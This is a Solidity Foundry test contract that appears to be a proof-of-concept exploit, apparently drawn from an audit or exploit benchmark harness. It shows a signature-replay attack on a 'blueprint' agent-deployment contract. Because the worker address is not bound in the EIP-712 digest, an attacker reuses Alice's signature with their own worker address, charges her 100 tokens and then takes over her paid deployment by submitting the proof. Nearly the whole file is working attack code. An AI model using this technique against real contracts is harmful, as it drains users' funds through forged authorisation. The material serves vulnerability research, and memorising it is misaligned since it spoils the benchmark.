// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9017_L10b2_r3 is ExhibitHarness {
    uint256 constant COST = 100e18;
    bytes32 constant PROJ = keccak256("param-substitution-project");
    string constant PROPOSAL = "base64Proposal";
    string constant SERVER = "https://server.example";

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);

        address alice = vm.addr(0xA11CE);
        mockToken.mint(alice, COST * 2);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("victim_loss_amount", COST);
        _impact("worker_hijack", 1);

        address alice = vm.addr(0xA11CE);
        address attacker = address(0xBEEF);
        address attackerWorker = address(0xCAFE);

        _victim(alice);
        _attacker(attacker);
        _attacker(attackerWorker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setup();

        (bytes memory sig, address signer) = generateSignature(PROJ, PROPOSAL, SERVER);
        assertEq(signer, alice, "signer mismatch");

        uint256 beforeBal = mockToken.balanceOf(alice);

        // Attacker substitutes privateWorkerAddress (not bound in the EIP-712 digest)
        // while reusing Alice's signature; Alice is still charged.
        vm.prank(attacker);
        bytes32 requestID = blueprint.createAgentWithTokenWithSig(
            PROJ, PROPOSAL, attackerWorker, SERVER, address(mockToken), sig
        );

        (, address deployWorker) = blueprint.requestDeploymentStatus(requestID);
        assertEq(deployWorker, attackerWorker, "worker not hijacked");
        assertEq(mockToken.balanceOf(alice), beforeBal - COST, "victim not charged");

        // Hijacked worker can now complete the deployment lifecycle (submit proof),
        // proving full control of Alice's paid deployment.
        vm.prank(attackerWorker);
        blueprint.submitProofOfDeployment(PROJ, requestID, "attacker-proof");
        assertEq(
            keccak256(bytes(blueprint.getDeploymentProof(requestID))),
            keccak256(bytes("attacker-proof")),
            "attacker worker could not submit proof"
        );
    }
}
